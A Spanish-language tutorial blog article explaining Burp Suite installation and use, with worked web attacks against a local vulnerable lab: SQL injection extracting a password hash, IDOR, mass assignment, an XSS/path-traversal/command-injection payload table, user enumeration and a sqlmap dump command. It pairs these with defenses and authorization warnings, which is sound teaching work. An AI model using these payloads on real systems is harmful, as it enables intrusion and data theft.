---
title: "Burp Suite: qué es, descarga y cómo usarlo (guía práctica)"
description: "Burp Suite: qué es, si es gratis, cómo descargarlo, el certificado y tu primera petición. Luego Repeater, Intruder, payloads probados, extensiones y defensas."
image: /burp-suite-web-application-penetration-testing.webp
draft: false
date: 2027-01-01
categories:
  - web-hacking
subcategories:
  - recon
tags:
  - burp suite
  - web fuzzing
  - web hacking
  - Web Application Security
  - Web Penetration Testing
featured: true
slug: burp-suite
keyword: burp suite
ai_label: translated
---
**Burp Suite es el programa que te permite ver y cambiar lo que el navegador envía a un sitio.** Es la herramienta básica de quien busca fallos en aplicaciones web. Aquí lo instalas, detienes la primera petición y aprendes a encontrar SQL injection, IDOR y otros errores con peticiones probadas.

## ¿Qué es Burp Suite y para qué sirve?

Burp Suite es un programa para comprobar la seguridad de sitios, aplicaciones web y APIs. Se sitúa **entre el navegador y el sitio**: ves cada petición, la detienes, la cambias y compruebas cómo responde el servidor. Este tipo de programa se llama **[proxy](/es/articulos/proxy/)**. Lo desarrolla PortSwigger.

![Burp Suite está entre el navegador y el sitio](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDQxNiIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtOYXZlZ2Fkb3IgfCBCdXJwIFN1aXRlIHwgU2l0aW8mcXVvdDssICZxdW90OzEgJmd0OyAyIHwgUHJlY2lvOiAxMDAmcXVvdDssICZxdW90OzIgJmd0OyAzIHwgUHJlY2lvIGNhbWJpYWRvOiAxJnF1b3Q7LCAmcXVvdDszICZndDsgMiB8IFJlc3B1ZXN0YSBkZWwgc2Vydmlkb3ImcXVvdDssICZxdW90OzIgJmd0OyAxIHwgUmVzcHVlc3RhIHBhcmEgbGVlciBvIGNhbWJpYXImcXVvdDtdXSI+CiAgPGRlZnM+CiAgICA8bWFya2VyIGlkPSJhcnJvdyIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmZmZmZiIvPgogICAgPC9tYXJrZXI+CiAgICA8bWFya2VyIGlkPSJhcnJvd1JlZCIgdmlld0JveD0iMCAwIDEwIDEwIiByZWZYPSI5IiByZWZZPSI1IiBtYXJrZXJXaWR0aD0iOCIgbWFya2VySGVpZ2h0PSI4IiBvcmllbnQ9ImF1dG8tc3RhcnQtcmV2ZXJzZSI+CiAgICAgIDxwYXRoIGQ9Ik0wLDAgTDEwLDUgTDAsMTAgeiIgZmlsbD0iI2ZmMDEwMyIvPgogICAgPC9tYXJrZXI+CiAgPC9kZWZzPgogIDxyZWN0IHdpZHRoPSI1NjAiIGhlaWdodD0iNDE2IiBmaWxsPSIjNmIwMDAxIi8+CiAgPGxpbmUgeDE9IjEwMS4zMzMiIHkxPSI3NSIgeDI9IjEwMS4zMzMiIHkyPSI0MDQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iMjgwIiB5MT0iNzUiIHgyPSIyODAiIHkyPSI0MDQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIxIiBzdHJva2UtZGFzaGFycmF5PSI2LDQiLz4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9Ijc1IiB4Mj0iNDU4LjY2NyIgeTI9IjQwNCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjExNC4xNDYiIHk9Ijg5IiB3aWR0aD0iMTUzLjA0MiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIxMTEiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjEuIFByZWNpbzogMTAwPC90ZXh0PgogIDxsaW5lIHgxPSIxMDEuMzMzIiB5MT0iMTM4IiB4Mj0iMjc2IiB5Mj0iMTM4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyNTcuMTgxIiB5PSIxNjIiIHdpZHRoPSIyMjQuMzA0IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjE4NCIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+Mi4gUHJlY2lvIGNhbWJpYWRvOiAxPC90ZXh0PgogIDxsaW5lIHgxPSIyODAiIHkxPSIyMTEiIHgyPSI0NTQuNjY3IiB5Mj0iMjExIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMzguNDk5IiB5PSIyMzUiIHdpZHRoPSIyNjEuNjY4IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjM2OS4zMzMiIHk9IjI1NyIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+My4gUmVzcHVlc3RhIGRlbCBzZXJ2aWRvcjwvdGV4dD4KICA8bGluZSB4MT0iNDU4LjY2NyIgeTE9IjI4NCIgeDI9IjI4NCIgeTI9IjI4NCIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjMiIG1hcmtlci1lbmQ9InVybCgjYXJyb3cpIi8+CiAgPHJlY3QgeD0iNjUuMjI1MyIgeT0iMzA4IiB3aWR0aD0iMjUwLjg4MyIgaGVpZ2h0PSI1OCIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIzMzAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIFJlc3B1ZXN0YSBwYXJhIGxlZXIgbzwvdGV4dD4KICA8dGV4dCB4PSIxOTAuNjY3IiB5PSIzNTMiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPmNhbWJpYXI8L3RleHQ+CiAgPGxpbmUgeDE9IjI4MCIgeTE9IjM4MCIgeDI9IjEwNS4zMzMiIHkyPSIzODAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjIwIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjEwMS4zMzMiIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPk5hdmVnYWRvcjwvdGV4dD4KICA8cmVjdCB4PSIxOTguNjY3IiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+QnVycCBTdWl0ZTwvdGV4dD4KICA8cmVjdCB4PSIzNzcuMzMzIiB5PSIyNCIgd2lkdGg9IjE2Mi42NjciIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjQ1OC42NjciIHk9IjU2LjUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMjAiIGZvbnQtd2VpZ2h0PSI3MDAiIGZpbGw9IiNmZmZmZmYiPlNpdGlvPC90ZXh0Pgo8L3N2Zz4K)

Es útil porque un sitio suele fiarse de lo que llega desde el navegador. Un campo bloqueado en la página no está bloqueado en la petición: con Burp lo cambias y descubres si el servidor lo comprueba de verdad.

| Herramienta | Qué hace |
| --- | --- |
| **Proxy** | Detiene, muestra y registra las peticiones |
| **Repeater** | Reenvía una petición cambiada a mano |
| **Intruder** | Prueba automáticamente una lista de valores |
| **Decoder** | Traduce Base64, URL y otros formatos |
| **Comparer** | Muestra las diferencias entre dos respuestas |
| **Sequencer** | Comprueba si los tokens son predecibles |
| **Escáner** | Busca vulnerabilidades por su cuenta, en la versión de pago |

## ¿Burp Suite es gratis? Community y Professional

Sí, la **Community Edition** es gratuita y basta para aprender y hacer pruebas a mano. La **Professional** cuesta 499 dólares, precio consultado en la web oficial el 1 de enero de 2027. La suscripción es personal y hay una prueba gratuita.

| Función | Community | Professional |
| --- | --- | --- |
| Proxy, Repeater, Decoder, Comparer | Sí | Sí |
| Intruder | Versión de demostración | Completo |
| Guardar el proyecto | No | Sí |
| Escáner automático | No | Sí |
| Collaborator para fallos ciegos | No | Sí |
| Búsqueda en todo el proyecto | No | Sí |
| Extensiones | Casi todas | Todas |

Elige la Professional si trabajas para clientes: guardar el proyecto y usar Collaborator ahorra horas. Existe también **Burp Suite DAST**, pensada para empresas que revisan muchos sitios de forma automática.

### Clave de licencia de Burp Suite Professional y crack

La clave de licencia llega con la suscripción o con la prueba gratuita. Las versiones «crack» que circulan por GitHub y foros son un pésimo negocio: por dentro de Burp pasan contraseñas, cookies y datos de clientes, y un programa modificado puede copiarlos.

## Descargar Burp Suite e instalarlo

Descárgalo desde **portswigger.net**. Hacen falta un sistema de 64 bits y al menos 4 GB de RAM, mejor 16 para los proyectos grandes.

| Sistema | Qué hacer |
| --- | --- |
| Windows | Descarga el instalador, ábrelo y sigue los pasos |
| Mac | Elige Intel o Apple Silicon. El archivo JAR no funciona en Apple Silicon |
| Linux | Descarga el instalador para tu máquina, Intel o ARM |
| Kali Linux | Instala el paquete `burpsuite` |

En Kali:

```bash
sudo apt update
sudo apt install burpsuite
burpsuite
```

En el primer arranque elige un proyecto temporal, deja las opciones que te propone y pulsa **Start Burp**.

## Cómo usar Burp Suite: la primera petición

Para empezar no tienes que configurar nada: Burp trae un **navegador ya listo**.

1. Abre **Proxy → Intercept** y pulsa **Open Browser**.
2. Ve a un sitio de prueba que tengas permiso para revisar.
3. Activa **Intercept on** y recarga la página: la petición se detiene en Burp.
4. Cambia un valor y pulsa **Forward** para enviarla, o **Drop** para descartarla.
5. Vuelve a **Intercept off** y navega con normalidad.

Normalmente trabajarás con la interceptación apagada. Todo queda en **Proxy → HTTP history**: usa cada función del sitio como un usuario cualquiera y después relee las peticiones con calma.

### Define el scope antes de probar

El **scope** es la lista de sitios que puedes probar. Haz clic derecho en una petición y elige **Add to scope**, luego filtra el historial para ver solo esos. Así no lanzas por error un ataque contra un servicio externo, como el de pagos.

## Certificado de Burp Suite para Firefox y Android

Con el navegador de Burp puedes saltarte este paso. Solo hace falta si usas otro navegador o un móvil: sin el certificado de Burp, los sitios HTTPS dan error.

**Firefox:**

1. En los ajustes de red pon el proxy `127.0.0.1:8080`, también para HTTPS.
2. Con Burp abierto ve a `http://burpsuite` y descarga **CA Certificate**.
3. Busca **Certificados** en los ajustes, abre **Ver certificados → Autoridades** y pulsa **Importar**.
4. Marca **Confiar en esta CA para identificar sitios web** y reinicia Firefox.

**Android:** en Burp crea un listener accesible desde la red; luego, en la Wi-Fi del móvil, pon como proxy la IP del ordenador. Exporta el certificado en formato DER, con extensión `.der`, e instálalo. A partir de **Android 7** muchas apps no aceptan los certificados añadidos por el usuario, y algunos pasos requieren un móvil de prueba con acceso root.

> Usa un perfil del navegador aparte y quita el certificado cuando termines. Quien tuviera la clave privada de tu Burp podría leer tu tráfico.

## Repeater: encontrar fallos a mano

Repeater es la herramienta que más vas a usar. Desde el historial pulsa **Ctrl+R**, cambia una sola cosa, pulsa **Send** y compara la respuesta. Los ejemplos vienen de una aplicación de prueba local, vulnerable a propósito.

### SQL injection

Una comilla simple tras el número rompe la consulta, es decir, la pregunta que el sitio hace a la base de datos:

```http
GET /product?id=1' HTTP/1.1
Host: 127.0.0.1:8099
```

```text
HTTP/1.0 500 Internal Server Error

OperationalError: unrecognized token: "'"
```

El error indica que el texto llega a la base de datos sin control. Con `1 ORDER BY 4--` aparece otro error, así que las columnas son tres. Entonces se piden los datos de otra tabla:

```http
GET /product?id=0%20UNION%20SELECT%20NULL,username,password%20FROM%20users-- HTTP/1.1
Host: 127.0.0.1:8099
```

```text
HTTP/1.0 200 OK

admin: 5f4dcc3b5aa765d61d8327deb882cf99
```

Ha aparecido el usuario admin con el hash de su contraseña. En una auditoría real, para en cuanto tengas la prueba: no hace falta descargar todos los usuarios.

### IDOR: ver los datos de otro

Alice tiene el pedido 101. Cambia el número por 102 y conserva su sesión:

```http
GET /api/orders/102 HTTP/1.1
Host: 127.0.0.1:8099
```

```text
{"id": 102, "owner": "bob", "total": 9}
```

El servidor ha mostrado el pedido de Bob. Este fallo se llama **IDOR**: el sitio comprueba quién eres, pero no si ese objeto es tuyo. Prueba siempre con dos cuentas tuyas.

### Mass assignment: hacerse admin con un campo de más

La página deja cambiar solo el nombre. Añade a mano el campo del rol:

```http
POST /api/me HTTP/1.1
Host: 127.0.0.1:8099
Content-Type: application/json

{"name":"alice","role":"admin"}
```

```text
{"name": "alice", "role": "admin"}
```

El servidor ha guardado todo lo que ha recibido. Para dar con los nombres de los campos mira las otras respuestas de la API: a menudo ya los muestran.

### Otros payloads para probar en Repeater

| Fallo | Qué enviar | Señal |
| --- | --- | --- |
| XSS | `<img src=x onerror=alert(1)>` | Vuelve igual en la página y el navegador lo ejecuta |
| Path traversal | `../../../../etc/hostname` | Ves el contenido del archivo |
| Command injection | `127.0.0.1;id` | Aparece el usuario del servidor |
| CSRF | La misma petición sin token | Se acepta igualmente |
| Control de accesos | La misma petición sin cookie | Recibes los datos igualmente |

En la URL recuerda codificar espacios y símbolos: selecciona el texto y pulsa **Ctrl+U**.

## Intruder: probar una lista de valores

Intruder repite la misma petición cambiando un punto, marcado con `§`. Mándasela con **Ctrl+I**.

| Tipo de ataque | Cómo funciona | Cuándo usarlo |
| --- | --- | --- |
| **Sniper** | Una lista, un punto cada vez | Buscar IDs, archivos, parámetros |
| **Battering ram** | El mismo valor en todos los puntos | Nombre de usuario repetido dos veces |
| **Pitchfork** | Varias listas que avanzan juntas | Pares ya conocidos de usuario y contraseña |
| **Cluster bomb** | Todas las combinaciones | Pocas entradas por lista; si no, se disparan |

Ejemplo: descubrir qué usuarios existen. El punto a cambiar es el nombre:

```http
POST /login HTTP/1.1
Host: 127.0.0.1:8099
Content-Type: application/x-www-form-urlencoded

username=§admin§&password=x
```

En el laboratorio con un usuario real la respuesta es `Wrong password`; con uno inventado, `User not found`. Ojo: aquí estado y longitud son **idénticos**, 200 y 14. Quien ordene solo por longitud no verá nada, así que usa **Grep - Match** sobre el texto del error.

Con la Community, Intruder va más lento. Para listas largas usa ffuf. Y antes de probar contraseñas revisa el bloqueo de cuentas: unos pocos intentos pueden dejar fuera a los usuarios reales.

## Burp Suite y sqlmap juntos

Cuando Repeater te da una sospecha, guarda la petición en un archivo con **Copy to file** y pásala a sqlmap. El archivo incluye cookies y cabeceras:

```bash
sqlmap -r request.txt -p id --batch --dump -T users
```

En el laboratorio extrajo la tabla `users`, pero también provocó 39 errores en el servidor. En un sitio de producción pregunta antes y limita la prueba al parámetro sospechoso.

## Collaborator: los fallos que no responden

A veces el servidor ejecuta tu payload pero no muestra nada. **Collaborator**, solo en la Professional, te da una dirección única. La metes en la petición con **Insert Collaborator payload**: si el servidor la contacta, tienes la prueba.

Es útil para SSRF (el servidor visita una dirección que eliges tú), XXE y command injection ciega. Pero un simple contacto DNS no basta: puede venir de un antivirus o de un filtro. Mira quién ha llamado y con qué protocolo.

## Extensiones de Burp Suite recomendadas

Se encuentran en **Extensions → BApp Store**. Estas funcionan también en la Community:

| Extensión | Para qué sirve |
| --- | --- |
| **Autorize** | Repite cada petición con un usuario con menos privilegios |
| **Param Miner** | Busca parámetros ocultos |
| **JWT Editor** | Lee y modifica tokens JWT |
| **Turbo Intruder** | Envía muchísimas peticiones, útil para las condiciones de carrera |
| **Logger++** | Registra y filtra las peticiones de todas las herramientas |

Empieza por Autorize: los fallos en los permisos son frecuentes y ningún escáner los entiende bien.

## El escáner de Burp Suite Professional

Desde **Dashboard → New scan** introduce la dirección y elige un modo. **Lightweight** dura como máximo 15 minutos y es un buen comienzo. El escáner envía datos reales en los formularios: puede crear pedidos, enviar correos o borrar contenido. Excluye esas páginas y revisa a mano cada resultado.

## Cómo defenderse de estos ataques

Bloquear Burp no sirve de nada: basta con usar otra herramienta. Lo que importa es lo que hace el servidor.

- **Comprueba todo en el servidor**: precio, rol y propietario nunca se leen desde el navegador.
- **Usa consultas con parámetros** contra la SQL injection, y muestra a los usuarios errores genéricos.
- **Acepta solo los campos previstos**: un campo de más hay que rechazarlo.
- **Responde igual** si el usuario no existe o la contraseña es errónea.
- **Limita los intentos** de acceso y activa la verificación en dos pasos.

En los logs busca muchos errores 500 desde la misma dirección, números de pedido consultados uno detrás de otro y comillas o etiquetas HTML en los parámetros. El nombre del programa, en cambio, se falsifica fácilmente.

## Problemas comunes con Burp Suite

| Problema | Causa | Solución |
| --- | --- | --- |
| El sitio no carga | La interceptación está activa | Pulsa Forward o apágala |
| Error de certificado | Falta el certificado de Burp | Impórtalo entre las autoridades |
| Ninguna petición en el historial | El navegador no usa el proxy | Revisa dirección y puerto, o usa el de Burp |
| Puerto 8080 ocupado | Lo usa otro programa | Cambia el puerto en los ajustes del Proxy |
| Una app del móvil no funciona | Acepta solo su propio certificado | Usa una versión de prueba de la app o un dispositivo de laboratorio |
| Burp va lento | Poca memoria o demasiado tráfico | Define el scope y cierra las pestañas inútiles |

## Burp Suite u OWASP ZAP: las alternativas

| Programa | Elígelo si |
| --- | --- |
| Burp Suite Community | Quieres aprender las pruebas a mano, con muchas guías disponibles |
| Burp Suite Professional | Haces pruebas como profesional |
| ZAP | Quieres un escáner gratuito y de código abierto |
| Caido | Buscas un proxy más reciente y ligero |

Para quien empieza, el consejo es Burp Community: los laboratorios y las guías casi siempre usan esa. ZAP es la opción adecuada cuando necesitas un escáner sin gastar dinero.

## Burp Suite Academy y certificación

La **[Web Security Academy](https://portswigger.net/web-security)** de PortSwigger es gratuita, con laboratorios prácticos en el navegador. Empieza por SQL injection, control de accesos y XSS: basta con Proxy y Repeater.

La certificación de Burp Suite se llama **Burp Suite Certified Practitioner (BSCP)**. Vale cinco años y para el examen hace falta una suscripción Professional activa.

## Preguntas frecuentes

**¿Usar Burp Suite es legal?** Sí. Es ilegal usarlo en sitios ajenos sin permiso por escrito. Para practicar, elige los laboratorios gratuitos.

**¿Burp Suite es un escáner de vulnerabilidades?** También, pero solo en la Professional. En la Community encuentras los fallos a mano.

**¿Burp Suite se sigue usando?** Sí, es una de las herramientas más usadas en las pruebas de aplicaciones web y se actualiza con frecuencia.

**¿Cuáles son los límites de Burp Suite?** La Community no guarda los proyectos, la Professional cuesta dinero y ninguna de las dos entiende por sí sola la lógica de tu sitio.

**¿Burp Suite funciona online?** No, es un programa que se instala en el ordenador.

## Fuentes

- [PortSwigger: ediciones y precio de Burp Suite](https://portswigger.net/burp/pro)
- [PortSwigger Docs: instalar Burp Suite](https://portswigger.net/burp/documentation/desktop/getting-started/system-requirements)
- [PortSwigger Docs: certificado del proxy](https://portswigger.net/burp/documentation/desktop/external-browser-config/certificate)
